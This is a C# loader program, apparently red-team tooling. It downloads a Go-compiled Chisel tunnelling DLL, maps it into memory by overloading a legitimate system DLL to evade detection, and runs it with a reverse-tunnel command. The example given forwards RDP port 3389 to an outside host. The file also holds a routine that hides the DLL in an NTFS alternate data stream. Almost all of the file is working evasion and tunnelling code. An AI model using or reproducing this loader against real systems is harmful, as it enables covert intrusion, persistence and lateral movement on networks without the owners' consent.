using System;
using System.Net;
using System.Runtime.InteropServices;
using System.ComponentModel;
using Microsoft.Win32.SafeHandles;

using DInvoke.Data;
using DInvoke.ManualMap;
using DInvoke.DynamicInvoke;

class Program
{

    // Delegate matching the exact signature of the exported Go function
    [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
    private delegate void RunChiselDelegate([MarshalAs(UnmanagedType.LPStr)] string args);

    [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
    private delegate void TestMeDelegate();

    [UnmanagedFunctionPointer(CallingConvention.StdCall)]
    private delegate bool DllMainDelegate(IntPtr hinstDLL, uint fdwReason, IntPtr lpvReserved);
    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Ansi)]
    private static extern IntPtr LoadLibrary(string lpFileName);

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Ansi, ExactSpelling = true)]
    private static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    // Native constants required for creating file streams
    private const uint GENERIC_WRITE = 0x40000000;
    private const uint CREATE_ALWAYS = 2;
    private const uint FILE_ATTRIBUTE_NORMAL = 0x80;

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Auto)]
    private static extern SafeFileHandle CreateFile(
        string lpFileName,
        uint dwDesiredAccess,
        uint dwShareMode,
        IntPtr lpSecurityAttributes,
        uint dwCreationDisposition,
        uint dwFlagsAndAttributes,
        IntPtr hTemplateFile);

    public static byte[] ReadDllBytes(string path)
    {
        if (path.Contains("://"))
        {
            using (var webClient = new System.Net.WebClient())
            {
                return webClient.DownloadData(path);
            }
        }
        return System.IO.File.ReadAllBytes(path);

    }

    private static bool DownloadToAdsPath(string sourcePath, string targetAdsPath)
    {
        try
        {
            byte[] dllBytes = ReadDllBytes(sourcePath);
            if (dllBytes == null || dllBytes.Length == 0) {
                Console.WriteLine($"[-] Failed to read DLL bytes from: " + sourcePath);
                return false;
            }
            SafeFileHandle handle = CreateFile(
                targetAdsPath, 
                GENERIC_WRITE, 
                0, 
                IntPtr.Zero, 
                CREATE_ALWAYS, 
                FILE_ATTRIBUTE_NORMAL, 
                IntPtr.Zero
            );
            if (handle.IsInvalid)
            {
                Console.WriteLine($"[-] Failed to create ADS file: " + targetAdsPath);
                return false;
            }
            using (var fs = new System.IO.FileStream(handle, System.IO.FileAccess.Write))
            {
                fs.Write(dllBytes, 0, dllBytes.Length);
            }
            return true;

        }
        catch (Exception ex)
        {
            Console.WriteLine($"[-] Error downloading to ADS path: {ex.Message}");
            return false;
        }
    }

    public static void Main(string[] args)
    {
        string dllLocation = "{dllLocation}"; // Default fallback if flag isn't provided
        string chiselCommand = "{chiselCommand}";
        string targetAdsPath = "{targetAdsPath}";
        string targetLegitDll = "{targetLegitDll}";
        // 1. Parse command-line flags manually for clean execution tracking
        for (int i = 0; i < args.Length; i++)
        {
            if (args[i].Equals("--location", StringComparison.OrdinalIgnoreCase) && i + 1 < args.Length)
            {
                Console.WriteLine($"[*] Overriding DLL location with: {args[i + 1]}");
                dllLocation = args[i + 1];
                i++;
            }
            else if (args[i].Equals("--command", StringComparison.OrdinalIgnoreCase) && i + 1 < args.Length)
            {
                Console.WriteLine($"[*] Overriding Chisel command with: {args[i + 1]}");
                chiselCommand = args[i + 1];
                i++;
            }
            else if (args[i].Equals("--targetAdsPath", StringComparison.OrdinalIgnoreCase) && i + 1 < args.Length)
            {
                Console.WriteLine($"[*] Target ADS path with: {args[i + 1]}");
                targetAdsPath = args[i + 1];
                i++;
            }
            else if (args[i].Equals("--targetLegitDll", StringComparison.OrdinalIgnoreCase) && i + 1 < args.Length)
            {
                Console.WriteLine($"[*] Overriding target legitimate DLL with: {args[i + 1]}");
                targetLegitDll = args[i + 1];
                i++;
            }
        }

        Console.WriteLine($"[*] Using DLL location: " + dllLocation);
        Console.WriteLine($"[*] Using Chisel command: " + chiselCommand);
        Console.WriteLine($"[*] Using target legitimate DLL: " + targetAdsPath);
        Console.WriteLine($"[*] Using target legit DLL: " + targetLegitDll);

        // 2. Validate input parameters
        if (string.IsNullOrEmpty(chiselCommand) || string.IsNullOrEmpty(targetAdsPath) || string.IsNullOrEmpty(targetLegitDll))
        {
            Console.WriteLine("[-] Missing required arguments.");
            Console.WriteLine("Usage: program.exe --location <path_to_dll> --command \"<chisel_arguments>\" --targetAdsPath <path_to_ads> --targetLegitDll <path_to_legit_dll>");
            Console.WriteLine("Example: program.exe --location C:\\Windows\\Tasks\\chisel.dll --command \"client http://10.10.10 R:3389\" --targetAdsPath C:\\Windows\\Tasks\\chisel.txt:chisel.dll --targetLegitDll C:\\Windows\\System32\\ver.dll");
            return;
        }

        
        Console.WriteLine($"[*] Attempting to dynamically map binary from: " + dllLocation);
        byte[] dllBytes = ReadDllBytes(dllLocation);
        if (dllBytes == null || dllBytes.Length == 0)
        {
            Console.WriteLine($"[-] Failed to read DLL bytes from: " + dllLocation);
            return;
        }
        // 3. Pin and load the native Go library into memory space
        Console.WriteLine($"[*] Mapping native library into memory.");
        
        PE.PE_MANUAL_MAP peModule = Overload.OverloadModule(dllBytes, targetLegitDll);
        if (peModule.ModuleBase == IntPtr.Zero)
        {
            Console.WriteLine($"[-] Failed to map native library into memory.");
            return;
        }

        if (!loadDllMain(peModule))
        {
            Console.WriteLine("[-] Failed to initialize Go runtime via DllMain.");
            return;
        }

        RunChisel(peModule, chiselCommand);
        
        // Spawns the execution loop
        //unChisel(chiselCommand);
        //RunChiselFromAds(targetAdsPath, chiselCommand);

        // Keep the master execution sequence running in the background to sustain the thread connection
        Console.WriteLine("[*] Core engine active. Press Enter to cleanly terminate operations.");
        Console.ReadLine();
    }

    private static void RunChiselFromAds(string adsPath, string chiselCommand)
    {
        IntPtr pDll = LoadLibrary(adsPath);
        if (pDll == IntPtr.Zero)
        {
            int err = Marshal.GetLastWin32Error();
            string errMsg = new Win32Exception(err).Message;
            Console.WriteLine($"[-] LoadLibrary Error {err}: {errMsg}");
            return;
        }

        // Extract the functional entry offset
        IntPtr pFunc = GetProcAddress(pDll, "RunChisel");
        if (pFunc == IntPtr.Zero)
        {
            Console.WriteLine("[-] GetProcAddress could not find export entry pointer.");
            return;
        }        
        var runChisel = (RunChiselDelegate)Marshal.GetDelegateForFunctionPointer(pFunc, typeof(RunChiselDelegate));
        if (runChisel == null)
        {
            Console.WriteLine("[-] Failed to prepare delegate for 'RunChisel' export.");
            return;
        }
        Console.WriteLine("[*] Executing 'RunChisel' from ADS path.");
        runChisel(chiselCommand); // Replace with actual command as needed

    }

    private static void RunChisel(PE.PE_MANUAL_MAP peModule, string chiselCommand)
    {
        
        Console.WriteLine($"[*] Locating export 'RunChisel' within mapped module.");
        IntPtr pFunc = Generic.GetExportAddress(peModule.ModuleBase, "RunChisel");
        if (pFunc == IntPtr.Zero)
        {
            Console.WriteLine($"[-] Failed to locate export 'RunChisel' within mapped module.");
            return;
        }
        Console.WriteLine($"[*] Preparing delegate for 'RunChisel' export.");
        var runChisel = (RunChiselDelegate)Marshal.GetDelegateForFunctionPointer(pFunc, typeof(RunChiselDelegate));

        if (runChisel == null)
        {
            Console.WriteLine($"[-] Failed to prepare delegate for 'RunChisel' export.");
            return;
        }
        Console.WriteLine($"[*] Executing mapped workspace module with command string: " + chiselCommand);
        runChisel(chiselCommand);
    }
    private static bool loadDllMain(PE.PE_MANUAL_MAP peModule)
    {
        Console.WriteLine("[*] Locating DLL entry point to initialize Go runtime tables...");

        // 1. Walk the NT optional header directly using unsafe pointers to extract the AddressOfEntryPoint
        IntPtr pDosHeader = peModule.ModuleBase;
        int e_lfanew = Marshal.ReadInt32(pDosHeader, 60);
        IntPtr pNtHeaders = new IntPtr(pDosHeader.ToInt64() + e_lfanew);
        int entryPointRVA = Marshal.ReadInt32(pNtHeaders, 40); // 40 is the offset for AddressOfEntryPoint in IMAGE_OPTIONAL_HEADER64

        if (entryPointRVA != 0)
        {
            IntPtr pDllMain = new IntPtr(peModule.ModuleBase.ToInt64() + entryPointRVA);
            Console.WriteLine($"[+] Found entry point offset at: 0x{pDllMain.ToInt64():X}");

            var callDllMain = (DllMainDelegate)Marshal.GetDelegateForFunctionPointer(pDllMain, typeof(DllMainDelegate));

            Console.WriteLine("[*] Calling DllMain with DLL_PROCESS_ATTACH (1) to initialize Go...");
            
            // Execute DllMain with DLL_PROCESS_ATTACH parameter to unpack Go's runtime threads
            bool initSuccess = callDllMain(peModule.ModuleBase, 1, IntPtr.Zero);
            Console.WriteLine($"[+] DllMain execution returned: {initSuccess}");
            return true;
        }
        else
        {
            Console.WriteLine("[-] Critical Error: No structural entry point found in binary PE header.");
            return false;
        }        
    }
    private static void TestMe(PE.PE_MANUAL_MAP peModule)
    {
        IntPtr pFunc = Generic.GetExportAddress(peModule.ModuleBase, "TestMe");
        if (pFunc == IntPtr.Zero)
        {
            Console.WriteLine($"[-] Failed to locate export 'TestMe' within mapped module.");
            return;
        }
        var testMe = (TestMeDelegate)Marshal.GetDelegateForFunctionPointer(pFunc, typeof(TestMeDelegate));
        if (testMe == null)
        {
            Console.WriteLine($"[-] Failed to prepare delegate for 'TestMe' export.");
            return;
        }
        testMe();
    }
}